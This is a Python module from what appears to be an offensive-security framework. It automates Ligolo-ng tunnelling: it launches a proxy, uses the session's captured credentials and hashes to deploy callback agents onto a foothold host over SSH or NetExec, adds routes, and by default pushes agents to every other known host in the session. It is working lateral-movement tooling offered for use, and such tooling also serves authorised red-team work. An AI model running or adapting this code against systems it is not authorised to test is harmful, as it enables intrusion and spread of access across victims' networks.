"""Bring up a Ligolo proxy, foothold tunnel, routes, and additional agents.

The controller uses Ligolo-ng's localhost API. Targets and credentials come from
the active PurpleSploit session; no target discovery or password parsing occurs
here. API credentials remain in a private runtime directory outside the repo.
"""

from __future__ import annotations

import argparse
import ipaddress
import json
import os
import re
import secrets
import shutil
import signal
import subprocess
import tempfile
import time
from pathlib import Path
from urllib.error import HTTPError, URLError
from urllib.request import Request, urlopen

from .ligolo import LigoloDeployModule


class LigoloAutoError(RuntimeError):
    """A public, non-secret reason for an incomplete setup."""


def _runtime_dir() -> Path:
    return Path(tempfile.gettempdir()) / f"purplesploit-ligolo-{os.getuid()}"


def _private_write(path: Path, contents: str) -> None:
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as handle:
        handle.write(contents)


class LigoloAPI:
    """The v0.9 Ligolo-ng JSON API, bound to localhost by the proxy launcher."""

    def __init__(self, port: int, password: str):
        self.base = f"http://127.0.0.1:{port}"
        self.password = password
        self.token = None

    def request(self, method: str, path: str, body=None):
        payload = None if body is None else json.dumps(body).encode("utf-8")
        headers = {"Content-Type": "application/json"}
        if self.token:
            headers["Authorization"] = self.token
        req = Request(self.base + path, data=payload, headers=headers, method=method)
        try:
            with urlopen(req, timeout=5) as response:
                return json.load(response)
        except HTTPError as exc:
            raise LigoloAutoError(f"ligolo_api_http_{exc.code}") from None
        except (URLError, TimeoutError, OSError, ValueError):
            raise LigoloAutoError("ligolo_api_unavailable") from None

    def authenticate(self) -> None:
        result = self.request("POST", "/api/auth", {
            "username": "purplesploit", "password": self.password})
        token = result.get("token") if isinstance(result, dict) else None
        if not isinstance(token, str) or not token:
            raise LigoloAutoError("ligolo_api_auth_failed")
        self.token = token
        if self.request("GET", "/api/v1/ping").get("message") != "pong":
            raise LigoloAutoError("ligolo_api_ping_failed")

    def agents(self) -> dict:
        result = self.request("GET", "/api/v1/agents")
        if not isinstance(result, dict):
            raise LigoloAutoError("ligolo_agents_unreadable")
        return result

    def ensure_interface_routes(self, interface: str, routes: list[str]) -> None:
        state = self.request("GET", "/api/v1/interfaces")
        if not isinstance(state, dict):
            raise LigoloAutoError("ligolo_interfaces_unreadable")
        if interface not in state:
            self.request("POST", "/api/v1/interfaces", {"Interface": interface})
            state = self.request("GET", "/api/v1/interfaces")
        entry = state.get(interface) or {}
        existing = {r.get("Destination") for r in (entry.get("Routes") or [])
                    if isinstance(r, dict)}
        missing = [route for route in routes if route not in existing]
        if missing:
            self.request("POST", "/api/v1/routes",
                         {"Interface": interface, "Route": missing})

    def start_tunnel(self, agent_id: str, interface: str) -> None:
        self.request("POST", f"/api/v1/tunnel/{int(agent_id)}",
                     {"Interface": interface})

    def routes_active(self, interface: str, routes: list[str]) -> bool:
        state = self.request("GET", "/api/v1/interfaces")
        entry = state.get(interface) if isinstance(state, dict) else None
        if not isinstance(entry, dict) or entry.get("Active") is not True:
            return False
        active = {r.get("Destination") for r in (entry.get("Routes") or [])
                  if isinstance(r, dict) and r.get("Active") is True}
        return all(route in active for route in routes)


def _validate(interface: str, routes: list[str], connect: str, agent: str) -> None:
    if not re.fullmatch(r"[A-Za-z][A-Za-z0-9_-]{0,14}", interface):
        raise LigoloAutoError("invalid_interface")
    if not routes:
        raise LigoloAutoError("route_required")
    for route in routes:
        try:
            ipaddress.ip_network(route, strict=True)
        except ValueError:
            raise LigoloAutoError("invalid_route") from None
    if not re.fullmatch(r"(?:[A-Za-z0-9.-]+|\[[0-9a-fA-F:]+\]):\d{1,5}", connect):
        raise LigoloAutoError("invalid_connect_address")
    if not 1 <= int(connect.rsplit(":", 1)[1]) <= 65535:
        raise LigoloAutoError("invalid_connect_address")
    if not Path(agent).is_file():
        raise LigoloAutoError("agent_binary_missing")


def _proxy_binary(value: str | None) -> str:
    binary = value or shutil.which("ligolo-proxy") or shutil.which("ligolo-ng")
    if not binary or not Path(binary).is_file():
        raise LigoloAutoError("proxy_binary_missing")
    return str(Path(binary).resolve())


def start_proxy(*, binary: str | None, listen: str, api_port: int) -> LigoloAPI:
    """Start/reuse a daemon with a random API secret in a 0700 runtime folder."""
    directory = _runtime_dir()
    directory.mkdir(mode=0o700, exist_ok=True)
    os.chmod(directory, 0o700)
    state_file = directory / "state.json"
    if state_file.exists():
        try:
            state = json.loads(state_file.read_text())
            pid = int(state["pid"])
            os.kill(pid, 0)
            cmdline = Path(f"/proc/{pid}/cmdline").read_bytes().decode(errors="ignore")
            if str(directory / "ligolo-ng.yaml") not in cmdline:
                raise ProcessLookupError
            if state.get("api_port") != api_port or state.get("listen") != listen:
                raise LigoloAutoError("existing_proxy_state_conflicts")
            api = LigoloAPI(api_port, state["password"])
            api.authenticate()
            return api
        except (ProcessLookupError, FileNotFoundError):
            state_file.unlink()
        except (OSError, ValueError, KeyError, LigoloAutoError):
            raise LigoloAutoError("existing_proxy_state_conflicts") from None

    proxy = _proxy_binary(binary)
    password = secrets.token_urlsafe(32)
    secret = secrets.token_hex(32)
    config = directory / "ligolo-ng.yaml"
    _private_write(config, (
        "proxy:\n"
        f"  selfcertcache: '{directory / 'selfcerts'}'\n"
        f"  historyfile: '{directory / 'history'}'\n"
        "web:\n  enabled: true\n  enableui: false\n"
        f"  listen: '127.0.0.1:{api_port}'\n"
        f"  secret: '{secret}'\n"
        f"  users:\n    purplesploit: '{password}'\n"))
    log_fd = os.open(directory / "proxy.log", os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600)
    with os.fdopen(log_fd, "ab") as log:
        try:
            process = subprocess.Popen(
                [proxy, "-daemon", "-selfcert", "-config", str(config),
                 "-laddr", listen, "-api-laddr", f"127.0.0.1:{api_port}"],
                stdin=subprocess.DEVNULL, stdout=log, stderr=subprocess.STDOUT,
                start_new_session=True, cwd=directory)
        except OSError:
            raise LigoloAutoError("proxy_start_failed") from None
    api = LigoloAPI(api_port, password)
    deadline = time.monotonic() + 15
    while time.monotonic() < deadline:
        if process.poll() is not None:
            break
        try:
            api.authenticate()
            _private_write(state_file, json.dumps({
                "pid": process.pid, "password": password,
                "api_port": api_port, "listen": listen, "binary": proxy}))
            return api
        except LigoloAutoError:
            time.sleep(0.25)
    process.terminate()
    raise LigoloAutoError("proxy_start_failed")


def stop_proxy() -> bool:
    directory = _runtime_dir()
    state_file = directory / "state.json"
    if not state_file.exists():
        return False
    try:
        state = json.loads(state_file.read_text())
        pid = int(state["pid"])
    except (OSError, ValueError, KeyError):
        raise LigoloAutoError("proxy_state_unreadable") from None
    config = str(directory / "ligolo-ng.yaml")
    try:
        cmdline = (Path(f"/proc/{pid}/cmdline").read_bytes()).decode(errors="ignore")
        if config not in cmdline:
            raise LigoloAutoError("proxy_pid_unverified")
        os.kill(pid, signal.SIGTERM)
    except (ProcessLookupError, FileNotFoundError):
        pass
    shutil.rmtree(directory)
    return True


def _wait_new_agent(api: LigoloAPI, previous: set[str], *, timeout=25) -> str:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        agents = api.agents()
        new = sorted((set(agents) - previous), key=lambda key: int(key))
        if new:
            return new[0]
        time.sleep(0.4)
    raise LigoloAutoError("agent_not_connected")


def _wait_tunnel(api: LigoloAPI, agent_id: str, *, timeout=20) -> None:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        agent = api.agents().get(agent_id) or {}
        if agent.get("Running") is True:
            return
        time.sleep(0.4)
    raise LigoloAutoError("tunnel_not_running")


def _wait_routes(api: LigoloAPI, interface: str, routes: list[str], *, timeout=10) -> None:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if api.routes_active(interface, routes):
            return
        time.sleep(0.4)
    raise LigoloAutoError("routes_not_active")


def _deploy(framework, host: str, agent: str, connect: str, *, target_os: str,
            ssh_key: str | None) -> dict:
    credential = framework.session.credentials.get_current() or {}
    if not credential.get("username"):
        raise LigoloAutoError("active_credential_required")
    module = LigoloDeployModule(framework)
    for key, value in {
        "RHOST": host, "USERNAME": credential["username"],
        "PASSWORD": (None if target_os == "linux" else credential.get("password")),
        "HASH": credential.get("hash"),
        "DOMAIN": credential.get("domain") or "", "LOCAL_FILE": agent,
        "LIGOLO_SERVER": connect, "SSH_KEY": ssh_key,
        "TARGET_OS": target_os,
    }.items():
        module.set_option(key, value)
    if target_os == "linux":
        return module.deploy_via_ssh()
    return module.deploy_via_nxc()


def bring_up(framework, *, api: LigoloAPI, foothold: str, agent: str,
             connect: str, routes: list[str], interface: str = "ligolo",
             target_os: str = "windows", ssh_key: str | None = None,
             disperse: bool = True, linux_agent: str | None = None,
             windows_agent: str | None = None) -> dict:
    """Deploy foothold, start its tunnel, then deploy to reachable session hosts."""
    _validate(interface, routes, connect, agent)
    before = set(api.agents())
    first = _deploy(framework, foothold, agent, connect,
                    target_os=target_os, ssh_key=ssh_key)
    if not first.get("success"):
        raise LigoloAutoError("foothold_deploy_failed")
    agent_id = _wait_new_agent(api, before)
    api.ensure_interface_routes(interface, routes)
    api.start_tunnel(agent_id, interface)
    _wait_tunnel(api, agent_id)
    _wait_routes(api, interface, routes)
    result = {"success": True, "foothold": foothold, "interface": interface,
              "routes": routes, "tunnel_agent_id": agent_id,
              "dispersed": [], "failed": []}
    if not disperse:
        return result
    targets = framework.session.targets.list()
    seen = {foothold}
    for target in targets:
        host = target.get("ip")
        if not host or host in seen:
            continue
        seen.add(host)
        prior = set(api.agents())
        os_name = str(target.get("os") or target_os).lower()
        host_os = "linux" if "linux" in os_name else "windows"
        host_agent = ((linux_agent if host_os == "linux" else windows_agent)
                      or (agent if host_os == target_os else None))
        if not host_agent or not Path(host_agent).is_file():
            result["failed"].append(host)
            continue
        outcome = _deploy(framework, host, host_agent, connect,
                          target_os=host_os,
                          ssh_key=ssh_key)
        if outcome.get("success"):
            try:
                _wait_new_agent(api, prior)
                result["dispersed"].append(host)
                continue
            except LigoloAutoError:
                pass
        result["failed"].append(host)
    return result


def command(framework, display, args: list[str]) -> None:
    """TUI entry point. Uses the selected target/credential and session host list."""
    parser = argparse.ArgumentParser(prog="ligolo auto")
    parser.add_argument("action", nargs="?", default="start", choices=("start", "stop"))
    parser.add_argument("--agent")
    parser.add_argument("--windows-agent")
    parser.add_argument("--linux-agent")
    parser.add_argument("--proxy")
    parser.add_argument("--connect")
    parser.add_argument("--listen", default="0.0.0.0:11601")
    parser.add_argument("--api-port", type=int, default=18080)
    parser.add_argument("--foothold")
    parser.add_argument("--route", action="append", default=[])
    parser.add_argument("--interface", default="ligolo")
    parser.add_argument("--os", choices=("windows", "linux"), default="windows")
    parser.add_argument("--ssh-key")
    parser.add_argument("--no-disperse", action="store_true")
    try:
        options = parser.parse_args(args)
        if options.action == "stop":
            display.print_info("Ligolo proxy stopped" if stop_proxy() else "No auto proxy is running")
            return
        current = framework.session.targets.get_current() or {}
        foothold = options.foothold or current.get("ip")
        if not foothold or not options.agent or not options.connect:
            raise LigoloAutoError("foothold_agent_connect_required")
        _validate(options.interface, options.route, options.connect, options.agent)
        if not 1 <= options.api_port <= 65535:
            raise LigoloAutoError("invalid_api_port")
        api = start_proxy(binary=options.proxy, listen=options.listen,
                          api_port=options.api_port)
        report = bring_up(framework, api=api, foothold=foothold,
                          agent=options.agent, connect=options.connect,
                          routes=options.route, interface=options.interface,
                          target_os=options.os, ssh_key=options.ssh_key,
                          disperse=not options.no_disperse,
                          windows_agent=options.windows_agent,
                          linux_agent=options.linux_agent)
        display.print_success(
            f"Ligolo tunnel active on {report['interface']}; "
            f"{len(report['dispersed'])} additional agents connected")
        if report["failed"]:
            display.print_warning(
                f"Agent deployment unconfirmed on {len(report['failed'])} session hosts")
    except LigoloAutoError as exc:
        display.print_error(str(exc))
    except SystemExit as exc:
        if exc.code:
            display.print_error("ligolo_auto_usage_error")
